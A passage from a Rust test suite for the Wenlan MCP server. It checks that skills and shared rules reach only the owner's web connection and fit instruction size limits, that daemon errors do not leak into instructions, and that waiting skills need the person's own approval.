        .expect(1)
        .mount(&mock)
        .await;
    Mock::given(method("POST"))
        .and(path("/api/rules/personal/skills/read"))
        .and(wiremock::matchers::body_json(
            serde_json::json!({"name": "release-notes"}),
        ))
        .respond_with(ResponseTemplate::new(200).set_body_json(held_read()))
        .expect(1)
        .mount(&mock)
        .await;
    let web = web_owner(mock.uri());
    assert!(web
        .visible_tools()
        .iter()
        .any(|tool| tool.name == "read_skill"));
    assert!(web.local_only_refusal("read_skill").is_none());
    assert!(web.web_write_refusal("read_skill").is_none());
    let instructions = web.get_info().instructions.unwrap();
    assert!(
        instructions.contains("First, read_personal_rules: it lists skills"),
        "{instructions}"
    );

    let listed = web
        .read_skill_impl(ReadSkillParams::default())
        .await
        .unwrap();
    let content = listed.structured_content.unwrap();
    // Where a skill sits on disk is the app's, not the AI tool's.
    assert!(content.get("tools").is_none(), "{content}");
    assert!(content["skills"][0].get("delivered").is_none(), "{content}");
    let list: wenlan_types::held_skills::HeldSkillsList = serde_json::from_value(content).unwrap();
    assert_eq!(list.skills[0].name, "release-notes");
    let read = web
        .read_skill_impl(ReadSkillParams {
            name: Some("release-notes".into()),
            file: None,
        })
        .await
        .unwrap();
    let read: wenlan_types::held_skills::HeldSkillRead =
        serde_json::from_value(read.structured_content.unwrap()).unwrap();
    assert!(read.text.contains("Group by area."));
    // A file without a skill name is refused before any request.
    assert!(web
        .read_skill_impl(ReadSkillParams {
            name: None,
            file: Some("SKILL.md".into()),
        })
        .await
        .is_err());
}

/// UX-SKILL-35: a teammate's AI tool, a web connection limited to one Space
/// and the query-only profile never list or reach the person's skills.
#[tokio::test]
async fn ux_skill_35_other_remote_connections_never_read_held_skills() {
    let _env = crate::lock_state::ENV_LOCK.lock().await;
    let mock = MockServer::start().await;
    let member = WenlanMcpServer::new_with_identity(
        WenlanClient::new(mock.uri()),
        TransportMode::Http,
        crate::client::AgentIdentity::new("remote-mcp".into(), false)
            .for_team_member("member".into()),
        None,
    )
    .with_tool_profile(ToolProfile::WebWrite);
    let pinned = web_owner(mock.uri()).with_space_pin("Design".into());
    let query = server(mock.uri(), TransportMode::Http).with_tool_profile(ToolProfile::QueryOnly);
    for (label, remote) in [("member", &member), ("pinned", &pinned), ("query", &query)] {
        assert!(
            !remote
                .visible_tools()
                .iter()
                .any(|tool| tool.name == "read_skill"),
            "{label}"
        );
        assert!(
            remote.local_only_refusal("read_skill").is_some()
                || remote.web_write_refusal("read_skill").is_some()
                || remote.query_only_refusal("read_skill").is_some(),
            "{label}"
        );
        assert!(
            remote
                .read_skill_impl(ReadSkillParams::default())
                .await
                .is_err(),
            "{label}"
        );
        assert!(
            !remote
                .get_info()
                .instructions
                .unwrap_or_default()
                .contains("read_skill"),
            "{label}"
        );
    }
    // The Space lock closes it too.
    std::env::set_var("WENLAN_SPACE", "Design");
    crate::lock_state::init_from_env();
    let locked = web_owner(mock.uri());
    let locked_lists = locked
        .visible_tools()
        .iter()
        .any(|tool| tool.name == "read_skill");
    let locked_read = locked.read_skill_impl(ReadSkillParams::default()).await;
    std::env::remove_var("WENLAN_SPACE");
    crate::lock_state::init_from_env();
    assert!(!locked_lists);
    assert!(locked_read.is_err());
    assert!(sent(&mock).await.is_empty());
}

/// Over local stdio every profile that lists skill tools reads them.
#[tokio::test]
async fn read_skill_is_listed_over_local_stdio_in_standard_daily_and_plugin() {
    for profile in [
        ToolProfile::Standard,
        ToolProfile::Daily,
        ToolProfile::Plugin,
    ] {
        let listed = server("http://127.0.0.1:9".into(), TransportMode::Stdio)
            .with_tool_profile(profile)
            .visible_tools();
        assert!(
            listed.iter().any(|tool| tool.name == "read_skill"),
            "{profile:?}"
        );
    }
}

async fn shared_rules_daemon(response: ResponseTemplate) -> MockServer {
    let mock = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/api/rules/personal/show"))
        .and(wiremock::matchers::body_json(
            serde_json::json!({"layer": {"kind": "shared"}}),
        ))
        .respond_with(response)
        .mount(&mock)
        .await;
    mock
}

fn shared_rules_reply(text: &str) -> ResponseTemplate {
    ResponseTemplate::new(200).set_body_json(serde_json::json!({
        "layer": {"kind": "shared"}, "text": text, "origins": [], "affected_tools": []
    }))
}

async fn opened_instructions(server: &WenlanMcpServer) -> String {
    server
        .with_owner_rules(server.get_info().instructions.unwrap())
        .await
}

const POINTER: &str = "Call read_personal_rules. Use read_skill for matching skills.";

fn first_line(text: &str) -> &str {
    text.lines().next().unwrap_or_default()
}

/// The owner's web AI app gets the shared rules in its instructions when the
/// connection opens, first, so they outlast a summary of the conversation and
/// reach tools that pass on only the first line.
#[tokio::test]
async fn ux_skill_49_the_owners_web_ai_app_gets_the_shared_rules_when_it_connects() {
    let _env = crate::lock_state::ENV_LOCK.lock().await;
    let mock = shared_rules_daemon(shared_rules_reply(
        "Keep answers short.\nNo emoji.\nUse pnpm.",
    ))
    .await;
    let web = web_owner(mock.uri());
    let instructions = opened_instructions(&web).await;
    assert_eq!(first_line(&instructions), OWNER_RULES_FOLLOW_LINE);
    assert!(instructions.starts_with(&format!(
        "{OWNER_RULES_FOLLOW_LINE}\n\nKeep answers short.\nNo emoji.\nUse pnpm.\n\n{OWNER_RULES_PROVENANCE}\n\nWenlan gives this app the user"
    )));
    assert!(instructions.contains("First, read_personal_rules: it lists skills"));
    assert!(!instructions.contains(POINTER), "{instructions}");
    assert!(!instructions.contains("Claude"), "{instructions}");
    assert_eq!(instructions.matches("Keep answers short.").count(), 1);
}

/// The first lines are one line each, short enough for the tool that passes
/// on the least (Codex CLI 0.172.0: about 170 characters, 2026-12-09).
#[test]
fn ux_skill_49_the_first_line_is_one_short_line() {
    for line in [OWNER_RULES_FOLLOW_LINE, OWNER_RULES_READ_LINE] {
        assert!(!line.contains('\n'), "{line}");
        assert!(line.chars().count() <= OWNER_FIRST_LINE_MAX_CHARS, "{line}");
        assert!(line.contains("read_personal_rules"));
        assert!(line.contains("summarized"));
        assert!(
            line.contains("read_skill")
                && line.contains("matching skills")
                && line.contains("Before answering"),
            "{line}"
        );
    }
}

/// Nobody but the owner's whole-library web app, and no other profile, gets
/// the rules or even causes a daemon call.
#[tokio::test]
async fn ux_skill_49_other_connections_never_get_the_rules_in_their_instructions() {
    let _env = crate::lock_state::ENV_LOCK.lock().await;
    let mock = shared_rules_daemon(shared_rules_reply("Private rule.")).await;
    let member = WenlanMcpServer::new_with_identity(
        WenlanClient::new(mock.uri()),
        TransportMode::Http,
        crate::client::AgentIdentity::new("remote-mcp".into(), false)
            .for_team_member("member".into()),
        None,
    )
    .with_tool_profile(ToolProfile::WebWrite);
    let pinned = web_owner(mock.uri()).with_space_pin("Design".into());
    let query = server(mock.uri(), TransportMode::Http).with_tool_profile(ToolProfile::QueryOnly);
    let stdio = server(mock.uri(), TransportMode::Stdio);
    for (label, remote) in [
        ("member", &member),
        ("pinned", &pinned),
        ("query", &query),
        ("stdio", &stdio),
    ] {
        let before = remote.get_info().instructions.unwrap();
        let after = opened_instructions(remote).await;
        assert_eq!(before, after, "{label}");
        assert!(!after.contains("Private rule."), "{label}");
        if label != "stdio" {
            assert!(!first_line(&after).contains("read_skill"), "{label}");
        }
    }
    std::env::set_var("WENLAN_SPACE", "Design");
    crate::lock_state::init_from_env();
    let locked = web_owner(mock.uri());
    let locked_after = opened_instructions(&locked).await;
    std::env::remove_var("WENLAN_SPACE");
    crate::lock_state::init_from_env();
    assert!(!locked_after.contains("Private rule."));
    assert!(sent(&mock).await.is_empty());
}

/// A daemon that fails or never answers leaves the AI told to read the rules
/// first; one with no shared rules leaves the instructions as they were. No
/// daemon words reach the instructions.
#[tokio::test]
async fn ux_skill_49_a_daemon_that_cannot_give_the_rules_sends_the_ai_to_read_them() {
    let _env = crate::lock_state::ENV_LOCK.lock().await;
    let failing = shared_rules_daemon(
        ResponseTemplate::new(500).set_body_string("boom: /Users/x/secret-path token=abc"),
    )
    .await;
    let slow = shared_rules_daemon(
        shared_rules_reply("Late rule.").set_delay(std::time::Duration::from_secs(10)),
    )
    .await;
    for (label, mock) in [("failing", &failing), ("slow", &slow)] {
        let web = web_owner(mock.uri());
        let before = web.get_info().instructions.unwrap();
        let started = std::time::Instant::now();
        let after = opened_instructions(&web).await;
        assert_eq!(first_line(&after), OWNER_RULES_READ_LINE, "{label}");
        assert_eq!(
            after,
            format!(
                "{OWNER_RULES_READ_LINE}\n\n{}",
                before.strip_prefix(&format!("{POINTER}\n\n")).unwrap()
            ),
            "{label}"
        );
        assert!(!after.contains(POINTER), "{label}");
        assert!(
            !after.contains("secret-path") && !after.contains("Late rule"),
            "{label}"
        );
        assert!(
            started.elapsed() < std::time::Duration::from_secs(6),
            "{label}"
        );
    }
    // Nothing to follow: today's wording, unchanged.
    let empty = shared_rules_daemon(shared_rules_reply("  \n")).await;
    let web = web_owner(empty.uri());
    let before = web.get_info().instructions.unwrap();
    assert_eq!(opened_instructions(&web).await, before);
    assert!(before.contains(POINTER));
    assert_eq!(first_line(&before), POINTER);
}

/// The rules ride only when the whole instructions fit what Claude Code keeps
/// (4,096 characters); they are never cut, and one more character sends the
/// AI to read them instead.
#[tokio::test]
async fn ux_skill_49_rules_ride_only_when_the_whole_instructions_fit() {
    let _env = crate::lock_state::ENV_LOCK.lock().await;
    let base = web_owner("http://127.0.0.1:9".into())
        .get_info()
        .instructions
        .unwrap();
    let fixed = owner_instructions_with_rules(&base, "").chars().count();
    let room = OWNER_INSTRUCTIONS_MAX_CHARS - fixed;
    let fits = "a".repeat(room);
    let mock = shared_rules_daemon(shared_rules_reply(&fits)).await;
    let instructions = opened_instructions(&web_owner(mock.uri())).await;
    assert_eq!(instructions.chars().count(), OWNER_INSTRUCTIONS_MAX_CHARS);
    assert_eq!(first_line(&instructions), OWNER_RULES_FOLLOW_LINE);
    assert!(instructions.contains(&fits));

    let long = "b".repeat(room + 1);
    let mock = shared_rules_daemon(shared_rules_reply(&long)).await;
    let instructions = opened_instructions(&web_owner(mock.uri())).await;
    assert!(!instructions.contains("bbbb"), "rules must not be cut");
    assert_eq!(first_line(&instructions), OWNER_RULES_READ_LINE);
    assert!(instructions.contains("First, read_personal_rules: it lists skills"));
    assert!(instructions.chars().count() <= OWNER_INSTRUCTIONS_MAX_CHARS);
}

/// The decision counts UTF-16 units, not characters: one emoji keeps the
/// characters at the cap but puts the units one over, so the rules do not ride.
#[tokio::test]
async fn ux_skill_49_an_emoji_that_pushes_the_units_over_the_cap_keeps_the_rules_out() {
    let _env = crate::lock_state::ENV_LOCK.lock().await;
    let base = web_owner("http://127.0.0.1:9".into())
        .get_info()
        .instructions
        .unwrap();
    let room =
        OWNER_INSTRUCTIONS_MAX_CHARS - owner_instructions_with_rules(&base, "").chars().count();
    let rules = format!("{}\u{1F600}", "a".repeat(room - 1));
    assert_eq!(
        owner_instructions_with_rules(&base, &rules).chars().count(),
        OWNER_INSTRUCTIONS_MAX_CHARS
    );
    let mock = shared_rules_daemon(shared_rules_reply(&rules)).await;
    let instructions = opened_instructions(&web_owner(mock.uri())).await;
    assert_eq!(first_line(&instructions), OWNER_RULES_READ_LINE);
    assert!(!instructions.contains('\u{1F600}'));
}

/// Rules ride only in an HTTP handshake: a web-write server over stdio keeps
/// its instructions and asks the daemon nothing.
#[tokio::test]
async fn ux_skill_49_rules_do_not_ride_a_stdio_handshake() {
    let _env = crate::lock_state::ENV_LOCK.lock().await;
    let mock = shared_rules_daemon(shared_rules_reply("Private rule.")).await;
    let stdio = server(mock.uri(), TransportMode::Stdio).with_tool_profile(ToolProfile::WebWrite);
    let before = stdio.get_info().instructions.unwrap();
    assert_eq!(opened_instructions(&stdio).await, before);
    assert!(sent(&mock).await.is_empty());
}

/// The maintainer's own shared rules were about 2,600 characters on
/// 2026-12-09. A rules text of 2,700 must still ride along, which keeps the
/// general text short enough for a normal rule set.
#[tokio::test]
async fn ux_skill_49_a_normal_sized_rule_set_rides_along() {
    let _env = crate::lock_state::ENV_LOCK.lock().await;
    let rules = format!("{}\n", "Rule line, kept plain.\n".repeat(117));
    let rules = rules.trim().to_owned();
    let rules: String = rules
        .chars()
        .chain("x".chars().cycle())
        .take(2_700)
        .collect();
    assert_eq!(rules.chars().count(), 2_700);
    let mock = shared_rules_daemon(shared_rules_reply(&rules)).await;
    let instructions = opened_instructions(&web_owner(mock.uri())).await;
    assert_eq!(first_line(&instructions), OWNER_RULES_FOLLOW_LINE);
    assert!(instructions.contains(&rules));
    assert!(instructions.chars().count() <= OWNER_INSTRUCTIONS_MAX_CHARS);
}

/// The rules text appears once, right after the first line and before the
/// general text.
#[tokio::test]
async fn ux_skill_49_rules_text_sits_between_the_first_line_and_the_general_text() {
    let _env = crate::lock_state::ENV_LOCK.lock().await;
    let mock = shared_rules_daemon(shared_rules_reply("Zebra-rule: keep answers short.")).await;
    let instructions = opened_instructions(&web_owner(mock.uri())).await;
    assert_eq!(instructions.matches(OWNER_RULES_PROVENANCE).count(), 1);
    let (head, tail) = instructions.split_once(OWNER_RULES_PROVENANCE).unwrap();
    assert!(head.contains("Zebra-rule"));
    assert!(!tail.contains("Zebra-rule"));
    assert!(tail.contains("Wenlan gives this app the user"));
}

/// "Your skills" are the same names everywhere: an AI tool's `list_skills`
/// passes on the held skills and the ones a tool has that Wenlan does not
/// hold yet (an unheld local one, a too-large one), as `wenlan skills list
/// --json` and the Skills page list them; an installed skill whose safety
/// check did not pass once, with why.
#[tokio::test]
async fn ux_skill_12_list_skills_names_the_held_and_not_held_skills() {
    let mock = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path(held_skill_tool::HELD_SKILLS_PATH))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
            "skills": [{
                "name": "own", "store": "personal",
                "scope": {"kind": "every"}, "files": [], "shared": true, "version": "v1"
            }, {
                "name": "risky", "store": "registry",
                "scope": {"kind": "tools", "tools": []}, "files": [], "shared": false,
                "version": "v2", "withheld": true,
                "reason": "Its safety check did not pass, so Wenlan does not update it in your tools. Remove it, or install it again once its check passes."
            }],
            "notHeld": [
                {"name": "eli5", "tools": ["claudecode", "codexcli"]},
                {"name": "last30days", "tools": ["claudecode"], "tooLarge": true}
            ],
            "sharedCount": 1
        })))
        .mount(&mock)
        .await;
    let result = server(mock.uri(), TransportMode::Stdio)
        .list_skills_impl(ListSkillsParams {})
        .await
        .unwrap();
    assert_ne!(result.is_error, Some(true), "{}", text_of(&result));
    let list: wenlan_types::held_skills::HeldSkillsList =
        serde_json::from_value(result.structured_content.expect("structured list")).unwrap();
    let names: Vec<_> = list
        .skills
        .iter()
        .map(|skill| skill.name.as_str())
        .chain(list.not_held.iter().map(|skill| skill.name.as_str()))
        .collect();
    assert_eq!(names, ["own", "risky", "eli5", "last30days"]);
    // An installed skill whose check did not pass is named once, with why.
    assert!(list.skills[1].withheld);
    assert!(list.skills[1]
        .reason
        .as_deref()
        .is_some_and(|reason| reason.contains("safety check did not pass")));
    assert_eq!(list.not_held[0].tools, ["claudecode", "codexcli"]);
    assert!(list.not_held[1].too_large);
}

/// An AI tool takes back its own waiting suggestions on this computer: the
/// request names it like a save does, and the reply says what was taken back.
#[tokio::test]
async fn ux_skill_57_withdraw_skill_takes_back_only_what_the_daemon_found_waiting() {
    let mock = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/api/skills/registry/withdraw"))
        .and(header("x-agent-name", "agent"))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
            "withdrawn": ["retro"], "not_waiting": ["nothing"],
        })))
        .mount(&mock)
        .await;
    let result = server(mock.uri(), TransportMode::Stdio)
        .withdraw_skill(
            Parameters(WithdrawSkillParams {
                names: vec![" retro ".into(), "nothing".into(), " ".into()],
            }),
            rmcp::model::Extensions::default(),
        )
        .await
        .unwrap();
    assert_ne!(result.is_error, Some(true));
    assert_eq!(
        text_of(&result),
        "Took back: retro. Nothing of yours was waiting for: nothing."
    );
    let requests = mock.received_requests().await.unwrap();
    let body: serde_json::Value = serde_json::from_slice(&requests[0].body).unwrap();
    assert_eq!(body, serde_json::json!({"names": ["retro", "nothing"]}));
}

/// A waiting skill is answered by the person: the AI tool gets the page to
/// send them to on this computer, and is told it cannot answer it itself.
#[test]
fn ux_skill_57_a_waiting_skill_names_the_skills_page_the_person_opens() {
    let local = server("http://127.0.0.1:7878".into(), TransportMode::Stdio);
    let elsewhere = server("https://wenlan.example".into(), TransportMode::Stdio);
    for said in [local.skill_waits_here(), elsewhere.skill_waits_here()] {
        assert!(said.contains("Wenlan's Skills page"), "{said}");
        assert!(!said.contains("http"), "{said}");
        assert!(said.contains("You cannot answer it for them"), "{said}");
        // A person who approved in the chat is told that it did not count.
        assert!(said.contains("a yes they type in this chat"), "{said}");
    }
}

/// UX-SKILL-57: a save that the daemon keeps as a waiting suggestion of the
/// same text never takes that suggestion back through `replaces`.
#[test]
fn ux_skill_57_replaces_never_takes_back_the_skill_the_save_became() {
    let result = CallToolResult::structured(serde_json::json!({
        "status": "saved", "name": "retro", "delivery": null,
    }));
    assert_eq!(
        still_replaced(vec!["retro".into(), "improve-harness".into()], &result),
        ["improve-harness"]
    );
}
